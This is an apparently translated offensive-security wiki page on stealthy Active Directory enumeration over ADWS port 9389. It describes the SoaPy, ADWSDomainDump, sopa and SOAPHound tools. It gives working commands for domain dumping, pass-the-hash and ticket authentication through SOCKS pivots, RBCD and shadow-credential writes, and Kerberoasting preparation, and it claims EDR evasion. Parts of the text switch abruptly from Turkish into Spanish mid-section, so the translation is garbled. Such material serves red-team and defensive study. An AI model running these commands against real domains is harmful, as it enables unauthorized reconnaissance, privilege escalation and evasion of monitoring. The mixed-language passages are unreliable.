# <span class="translation-source-anchor" id="active-directory-web-services-adws-enumeration--stealth-collection"></span>Active Directory Web Services (ADWS) keşfi ve gizli veri toplama

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="what-is-adws"></span>ADWS nedir?

Active Directory Web Services (ADWS), **Windows Server 2008 R2'den bu yana tüm Etki Alanı Denetleyicilerinde varsayılan olarak etkindir** ve TCP **9389** bağlantı noktasını dinler.  Adına rağmen **HTTP kullanılmaz**.  Bunun yerine hizmet, LDAP tarzı verileri özel .NET çerçeveleme protokollerinden oluşan bir yığın üzerinden sunar:<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>

* MC-NBFX → MC-NBFSE → MS-NNS → MC-NMF

Trafik bu ikili SOAP çerçevelerinin içinde kapsüllendiğinden ve yaygın olmayan bir bağlantı noktasından geçtiğinden, **ADWS üzerinden yapılan keşfin denetlenmesi, filtrelenmesi veya imzalarla tespit edilmesi, klasik LDAP/389 ve 636 trafiğine kıyasla çok daha düşük olasılıktadır**.  Operatörler için bunun anlamı şudur:<sup>[[1]](#references)[[7]](#references)</sup>

* Daha gizli keşif – Mavi ekipler genellikle LDAP sorgularına odaklanır.
* SOCKS proxy üzerinden 9389/TCP tünelleyerek **Windows dışı ana makinelerden (Linux, macOS)** veri toplama özgürlüğü.
* LDAP üzerinden elde edeceğiniz verilerin aynısı (kullanıcılar, gruplar, ACL'ler, şema vb.) ve **yazma** işlemleri gerçekleştirme olanağı (ör. **RBCD** için `msDs-AllowedToActOnBehalfOfOtherIdentity`).

ADWS etkileşimleri WS-Enumeration üzerinden gerçekleştirilir: her sorgu, LDAP filtresini/özniteliklerini tanımlayan ve bir `Enumerate` iletisiyle başlar ve bir `EnumerationContext` GUID'si döndürür, ardından sunucunun belirlediği sonuç penceresine kadar veri aktaran bir veya daha fazla `Pull` iletisi gelir.<sup>[[7]](#references)</sup> Bağlamların süresi yaklaşık 30 dakika sonra dolar, bu nedenle araçların durumu kaybetmemek için ya sonuçları sayfalara bölmesi ya da filtreleri (CN başına önek sorguları) parçalaması gerekir.<sup>[[8]](#references)</sup> Güvenlik tanımlayıcıları istenirken SACL'leri hariç tutmak için `LDAP_SERVER_SD_FLAGS_OID` denetimini belirtin, aksi takdirde ADWS, SOAP yanıtından `nTSecurityDescriptor` özniteliğini doğrudan çıkarır.

> NOT: ADWS birçok RSAT GUI/PowerShell aracı tarafından da kullanılır; bu nedenle trafik, meşru yönetici etkinlikleri arasına karışabilir.

## <span class="translation-source-anchor" id="soapy--native-python-client"></span>SoaPy – Yerel Python İstemcisi

[SoaPy](https://github.com/logangoins/soapy), **ADWS protokol yığınının tamamen Python ile yeniden uygulanmış hâlidir**.  NBFX/NBFSE/NNS/NMF çerçevelerini bayt bayt oluşturur ve .NET çalışma zamanına ihtiyaç duymadan Unix benzeri sistemlerden veri toplamayı sağlar.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-features"></span>Temel özellikler

* **SOCKS üzerinden proxy kullanmayı** destekler (C2 implantlarından kullanım için elverişlidir).
* LDAP ile aynı ayrıntı düzeyindeki arama filtreleri: `-q '(objectClass=user)'`.
* RBCD, SPN'ler, hesap bayrakları ve anahtar kimlik bilgileri için hedefli **yazma** işlemleri.<sup>[[2]](#references)</sup>
* SOAPy çıktısı **BOFHound** tarafından ayrıştırılabilir ve BloodHound'a aktarılabilir.<sup>[[2]](#references)[[3]](#references)</sup>
* İnsanlar tarafından okunabilirlik gerektiğinde zaman damgalarını / `userAccountControl` değerini daha anlaşılır hâle getiren `--parse` bayrağı.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="targeted-collection-flags--write-operations"></span>Hedefli toplama bayrakları ve yazma işlemleri

SoaPy, ADWS üzerinden en yaygın LDAP keşif görevlerini yineleyen seçilmiş anahtarlarla birlikte gelir: `--users`, `--computers`, `--groups`, `--spns`, `--asreproastable`, `--admins`, `--constrained`, `--unconstrained`, `--rbcds`, özel veri çekme işlemleri için ham `--query` / `--filter` seçeneklerinin yanı sıra. Bunları `--rbcd <source>` (`msDs-AllowedToActOnBehalfOfOtherIdentity` ayarlar), `--spn <service/cn>` (hedefli Kerberoasting için SPN hazırlama) ve `--asrep` (`userAccountControl` içindeki `DONT_REQ_PREAUTH` değerini değiştirir) gibi yazma ilkelleriyle eşleştirin.<sup>[[2]](#references)</sup>

Yalnızca `samAccountName` ve `servicePrincipalName` değerlerini döndüren hedefli SPN arama örneği:

```bash
SOAPy corp.local/alice:'Winter2025!'@dc01.corp.local \
      --spns -f samAccountName,servicePrincipalName --parse
```

Bulguları hemen kullanıma hazır hâle getirmek için aynı ana bilgisayarı/kimlik bilgilerini kullanın: RBCD için önceden yapılandırılmış nesneleri `--rbcds` ile dökümleyin, ardından Kaynak Tabanlı Kısıtlı Yetkilendirme zincirini hazırlamak için `--rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'` uygulayın (istismar yolunun tamamı için bkz. [Kaynak Tabanlı Kısıtlı Yetkilendirme](resource-based-constrained-delegation.md)).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="installation-operator-host"></span>Kurulum (operatör ana bilgisayarı)

SOAPy CLI'ın güncel sürümünü upstream deposundan yükleyin; çalıştırılabilir dosyanın adı Unix benzeri sistemlerde büyük/küçük harfe duyarlıdır.<sup>[[2]](#references)[[9]](#references)</sup>

```bash
pipx install git+https://github.com/logangoins/SOAPy
```

### <span class="translation-source-anchor" id="ticket-only-collection-through-a-socks-pivot"></span>SOCKS pivotu üzerinden yalnızca biletle veri toplama

Bir erişim noktası düz metin parola olmadan bir Kerberos bileti sağlıyorsa, [Bileti İletme](pass-the-ticket.md) bölümünde açıklandığı şekilde `.kirbi` biletini `ccache` biçimine dönüştürün ve ardından SOAPy'yi bu önbelleği kullanacak şekilde ayarlayın. DC'nin LDAP hizmeti için bir bilet, belgelenmiş SOAPy ADWS iş akışında kullanılabilir; hem ADWS hem de Kerberos trafiğini pivot üzerinden yönlendirin.<sup>[[9]](#references)</sup>

```bash
KRB5CCNAME=ticket.ccache proxychains4 SOAPy -k \
  corp.local/alice@dc01.corp.local -q '(objectClass=computer)'
```

### <span class="translation-source-anchor" id="shadow-credentials-over-adws"></span>ADWS üzerinden gölge kimlik bilgileri

Geçerli sorumlu bir hedef nesnenin `msDS-KeyCredentialLink` özniteliğine yazabiliyorsa SOAPy, ADWS üzerinden bir anahtar kimlik bilgisi ekleyebilir ve buna karşılık gelen PFX'i dışa aktarabilir. Özniteliğin tamamını temizlemek yerine, yalnızca hedefi kaldırmak için döndürülen DeviceID'yi kaydedin. PFX'i, [Gölge Kimlik Bilgileri](acl-persistence-abuse/shadow-credentials.md) bölümünde açıklandığı şekilde PKINIT için kullanın.<sup>[[10]](#references)</sup>

```bash
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds add --shadow-target targetuser
# After use, remove only the DeviceID returned by the add action:
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds remove --shadow-target targetuser --device-id '<DEVICE_ID>'
```

## <span class="translation-source-anchor" id="adwsdomaindump--ldapdomaindump-over-adws-linuxwindows"></span>ADWSDomainDump – ADWS üzerinden LDAPDomainDump (Linux/Windows)

* LDAP sorgularını, LDAP imza algılamalarına yakalanma olasılığını azaltmak için TCP/9389 üzerinden yapılan ADWS çağrılarıyla değiştiren `ldapdomaindump` çatalı.
* `--force` belirtilmediği sürece 9389 bağlantı denetimini başlangıçta gerçekleştirir (bağlantı noktası taramaları gürültülü/filtrelenmişse yoklamayı atlar).
* README'de başarılı atlatma örneğiyle Microsoft Defender for Endpoint ve CrowdStrike Falcon'a karşı test edilmiştir.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Kurulum

```bash
pipx install .
```

### <span class="translation-source-anchor" id="usage"></span>Kullanım

```bash
adwsdomaindump -u 'thewoods.local\mathijs.verschuuren' -p 'password' -n 10.10.10.1 dc01.thewoods.local
```

Tipik çıktı, 9389 bağlantı denetiminin, ADWS bağlamasının ve dökümün başlangıç/bitiş kayıtlarını gösterir:

```text
[*] Connecting to ADWS host...
[+] ADWS port 9389 is reachable
[*] Binding to ADWS host
[+] Bind OK
[*] Starting domain dump
[+] Domain dump finished
```

## <span class="translation-source-anchor" id="sopa---a-practical-client-for-adws-in-golang"></span>Sopa - Golang'da ADWS için pratik bir istemci

soapy'ye benzer şekilde [sopa](https://github.com/Macmod/sopa), ADWS protokol yığınını (MS-NNS + MC-NMF + SOAP) Golang'da uygular ve şu tür ADWS çağrıları yapmak için komut satırı bayrakları sunar:<sup>[[5]](#references)</sup>

* **Nesne arama ve alma** - `query` / `get`
* **Nesne yaşam döngüsü** - `create [user|computer|group|ou|container|custom]` ve `delete`
* **Öznitelik düzenleme** - `attr [add|replace|delete]`
* **Hesap yönetimi** - `set-password` / `change-password`
* ve `groups`, `members`, `optfeature`, `info [version|domain|forest|dcs]` gibi diğerleri.

### <span class="translation-source-anchor" id="protocol-mapping-highlights"></span>Protokol eşlemesine genel bakış

* LDAP tarzı aramalar, öznitelik projeksiyonu, kapsam denetimi (Base/OneLevel/Subtree) ve sayfalandırma ile **WS-Enumeration** (`Enumerate` + `Pull`) üzerinden gerçekleştirilir.
* Tek bir nesneyi getirmek için **WS-Transfer** `Get` kullanılır; öznitelik değişiklikleri için `Put`, silme işlemleri için `Delete` kullanılır.
* Yerleşik nesne oluşturma işlemi **WS-Transfer ResourceFactory** kullanır; özel nesneler ise YAML şablonlarıyla yönlendirilen bir **IMDA AddRequest** kullanır.
* Parola işlemleri **MS-ADCAP** eylemleridir (`SetPassword`, `ChangePassword`).<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="unauthenticated-metadata-discovery-mex"></span>Kimlik doğrulamasız meta veri keşfi (mex)

ADWS, kimlik bilgisi olmadan WS-MetadataExchange sunar; bu da kimlik doğrulaması yapmadan önce erişimin açık olup olmadığını hızla doğrulamanın bir yoludur:<sup>[[5]](#references)</sup>

```bash
sopa mex --dc <DC>
```

### <span class="translation-source-anchor" id="dnsdc-discovery--kerberos-targeting-notes"></span>DNS/DC keşfi ve Kerberos hedefleme notları

`--dc` belirtilmez ve `--domain` verilirse Sopa, DC'leri SRV üzerinden çözümleyebilir. Aşağıdaki sırayla sorgulama yapar ve önceliği en yüksek hedefi kullanır:<sup>[[5]](#references)</sup>

```text
_ldap._tcp.<domain>
_kerberos._tcp.<domain>
```

Ağ bölümlere ayrılmış ortamlardaki hataları önlemek için operasyonel olarak DC tarafından denetlenen bir çözümleyici tercih edin:

* **Tüm** SRV/PTR/ileri aramaların DC DNS'i üzerinden yapılması için `--dns <DC-IP>` kullanın.
* UDP engellendiğinde veya SRV yanıtları büyük olduğunda `--dns-tcp` kullanın.
* `--dc` bir IP adresiyse sopa her zaman **ters PTR** araması yapar: ADWS `wsa:To` adres filtresi, Kerberos kullanılmasa bile bir FQDN gerektirir. Ters DNS bölgesi yoksa doğrudan bir DC FQDN'i belirtin.<sup>[[5]](#references)</sup>

Örnek (IP + Kerberos, DC üzerinden zorunlu DNS):

```bash
sopa info version --dc 192.168.1.10 --dns 192.168.1.10 -k --domain corp.local -u user -p pass
```

### <span class="translation-source-anchor" id="auth-material-options"></span>Kimlik doğrulama bilgisi seçenekleri

Düz metin parolaların yanı sıra sopa, ADWS kimlik doğrulaması için **NT karmalarını**, **Kerberos AES anahtarlarını**, **ccache** ve **PKINIT sertifikalarını** (PFX veya PEM) destekler. `--aes-key`, `-c` (ccache) veya sertifika tabanlı seçenekler kullanıldığında Kerberos varsayılan olarak devreye girer.<sup>[[5]](#references)</sup>

```bash
# NT hash
sopa --dc <DC> -d <DOMAIN> -u <USER> -H <NT_HASH> query --filter '(objectClass=user)'

# Kerberos ccache
sopa --dc <DC> -d <DOMAIN> -u <USER> -c <CCACHE> info domain
```

### <span class="translation-source-anchor" id="custom-object-creation-via-templates"></span>Şablonlarla özel nesne oluşturma

Herhangi bir nesne sınıfı için `create custom` komutu, IMDA `AddRequest` yapısına eşlenen bir YAML şablonunu kullanır:<sup>[[5]](#references)</sup>

* `parentDN` ve `rdn`, kapsayıcıyı ve göreli DN'yi tanımlar.
* `attributes[].name`, `cn` veya ad alanlı `addata:cn` değerini destekler.
* `attributes[].type` acepta `string|int|bool|base64|hex` o un `xsd:*` explícito.
* **No** incluyas `ad:relativeDistinguishedName` ni `ad:container-hierarchy-parent`; sopa los inyecta.
* Los valores `hex` se convierten a `xsd:base64Binary`; usa `value: ""` para establecer cadenas vacías.

## <span class="translation-source-anchor" id="soaphound--high-volume-adws-collection-windows"></span>SOAPHound: recopilación de ADWS de alto volumen (Windows)

[FalconForce SOAPHound](https://github.com/FalconForceTeam/SOAPHound), tüm LDAP etkileşimlerini ADWS içinde tutan ve BloodHound v4 ile uyumlu JSON üreten bir .NET toplayıcısıdır. Önce `objectSid`, `objectGUID`, `distinguishedName` ve `objectClass` için eksiksiz bir önbellek oluşturur (`--buildcache`), ardından bunu yüksek hacimli `--bhdump`, `--certdump` (ADCS) veya `--dnsdump` (AD ile tümleşik DNS) taramalarında yeniden kullanır; böylece DC'den yalnızca yaklaşık 35 kritik öznitelik çıkar. AutoSplit (`--autosplit --threshold <N>`) büyük ormanlarda 30 dakikalık EnumerationContext zaman aşımını aşmamak için sorguları CN önekine göre otomatik olarak parçalara ayırır.<sup>[[8]](#references)</sup>

Flujo de trabajo típico en una VM de operador unida al dominio:

```powershell
# Build cache (JSON map of every object SID/GUID)
SOAPHound.exe --buildcache -c C:\temp\corp-cache.json

# BloodHound collection in autosplit mode, skipping LAPS noise
SOAPHound.exe -c C:\temp\corp-cache.json --bhdump --autosplit --threshold 1200 --nolaps -o C:\temp\BH-output

# ADCS & DNS enrichment for ESC chains
SOAPHound.exe -c C:\temp\corp-cache.json --certdump -o C:\temp\BH-output
SOAPHound.exe --dnsdump -o C:\temp\dns-snapshot
```

Dışa aktarılan JSON, SharpHound/BloodHound iş akışlarına doğrudan entegre olur—grafik analizi fikirleri için [BloodHound metodolojisine](bloodhound.md) göz atın. AutoSplit, milyonlarca nesne içeren ormanlarda SOAPHound'u dayanıklı kılarken sorgu sayısını ADExplorer tarzı anlık görüntülerden daha düşük tutar.

## <span class="translation-source-anchor" id="stealth-ad-collection-workflow"></span>Flujo de trabajo de recopilación sigilosa de AD

Aşağıdaki iş akışı, tüm bunları Linux'tan yaparak ADWS üzerinden **etki alanı ve ADCS nesnelerini** listelemeyi, bunları BloodHound JSON biçimine dönüştürmeyi ve sertifika tabanlı saldırı yollarını araştırmayı gösterir:

1. Hedef ağdan kendi makinenize **9389/TCP için tünel açın** (ör. Chisel, Meterpreter, SSH dinamik port yönlendirme vb. aracılığıyla). Ham TCP istemcisini SOCKS üzerinden `proxychains4 SOAPy ...` ile yönlendirin (SOCKS5 adresini `proxychains4.conf` içinde yapılandırın); `HTTPS_PROXY` bu HTTP olmayan protokolü proxy üzerinden yönlendirmez.<sup>[[9]](#references)</sup>

2. **Recopila el objeto del dominio raíz:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -q '(objectClass=domain)' \
      | tee data/domain.log
```

3. **Recopila los objetos relacionados con ADCS del NC de configuración:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -dn 'CN=Configuration,DC=ludus,DC=domain' \
      -q '(|(objectClass=pkiCertificateTemplate)(objectClass=CertificationAuthority)(objectClass=pkiEnrollmentService)(objectClass=msPKI-Enterprise-Oid))' \
      | tee data/adcs.log
```

4. **Convierte a BloodHound:**

```bash
bofhound -i data --zip   # produces BloodHound.zip
```

5. **ZIP dosyasını yükleyin** BloodHound'un grafik arayüzünde ve sertifika üzerinden ayrıcalık yükseltme yollarını (ESC1, ESC8 vb.) ortaya çıkarmak için `MATCH (u:User)-[:Can_Enroll*1..]->(c:CertTemplate) RETURN u,c` gibi Cypher sorguları çalıştırın.

### <span class="translation-source-anchor" id="writing-msds-allowedtoactonbehalfofotheridentity-rbcd"></span>Escribir `msDs-AllowedToActOnBehalfOfOtherIdentity` (RBCD)

Hedef bilgisayar nesnesine yazma erişiminiz varsa, ham bir güvenlik tanımlayıcısı dizesi yerine SOAPy'nin RBCD eylemini kullanın. Burada `WEBSRV01$` denetim altındaki kaynak, `FILE01$` ise özniteliği değiştirilen hedeftir.<sup>[[2]](#references)</sup>

```bash
SOAPy ludus.domain/jdoe:'P@ssw0rd'@dc.ludus.domain \
      --rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'
```

Continúa la cadena Kerberos S4U en [Delegación restringida basada en recursos](resource-based-constrained-delegation.md).

## <span class="translation-source-anchor" id="tooling-summary"></span>Resumen de herramientas

| Amaç | Araç | Notlar |
|---------|------|-------|
| ADWS numaralandırması | [SoaPy](https://github.com/logangoins/soapy) | Python, SOCKS, okuma/yazma |
| Yüksek hacimli ADWS dökümü | [SOAPHound](https://github.com/FalconForceTeam/SOAPHound) | .NET, öncelikle önbellek, BH/ADCS/DNS modları |
| BloodHound aktarımı | [BOFHound](https://github.com/bohops/BOFHound) | SoaPy/ldapsearch günlüklerini dönüştürür |
| Sertifika güvenliğinin ihlali | [Certipy](https://github.com/ly4k/Certipy) | Aynı SOCKS üzerinden vekil sunucu aracılığıyla kullanılabilir |
| ADWS numaralandırması ve nesne değişiklikleri | [sopa](https://github.com/Macmod/sopa) | Bilinen ADWS uç noktalarıyla etkileşim kurmaya yönelik genel amaçlı istemci; numaralandırma, nesne oluşturma, öznitelik değişiklikleri ve parola değişikliklerine olanak tanır |



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [SpecterOps – SOAP(y) kullanmayı unutmayın – ADWS kullanarak gizli AD toplama için operatör kılavuzu](https://specterops.io/blog/2025/07/25/make-sure-to-use-soapy-an-operators-guide-to-stealthy-ad-collection-using-adws/)
- [2] [SoaPy GitHub](https://github.com/logangoins/soapy)
- [3] [BOFHound GitHub](https://github.com/bohops/BOFHound)
- [4] [ADWSDomainDump GitHub](https://github.com/mverschu/adwsdomaindump)
- [5] [Sopa GitHub](https://github.com/Macmod/sopa)
- [6] [Microsoft – MC-NBFX, MC-NBFSE, MS-NNS, MC-NMF belirtimleri](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nbfx/)
- [7] [IBM X-Force Red – ADWS aracılığıyla Active Directory ortamlarının gizlice numaralandırılması](https://logan-goins.com/2025-02-21-stealthy-enum-adws/)
- [8] [FalconForce – ADWS üzerinden Active Directory verilerini toplamak için SOAPHound aracı](https://falconforce.nl/soaphound-tool-to-collect-active-directory-data-via-adws/)
- [9] [SOAPy Wiki – Keşif](https://github.com/logangoins/SOAPy/wiki/Recon)
- [10] [SOAPy Wiki – Sömürü Sonrası](https://github.com/logangoins/SOAPy/wiki/Post%E2%80%90Exploitation)
{{#include ../../banners/hacktricks-training.md}}
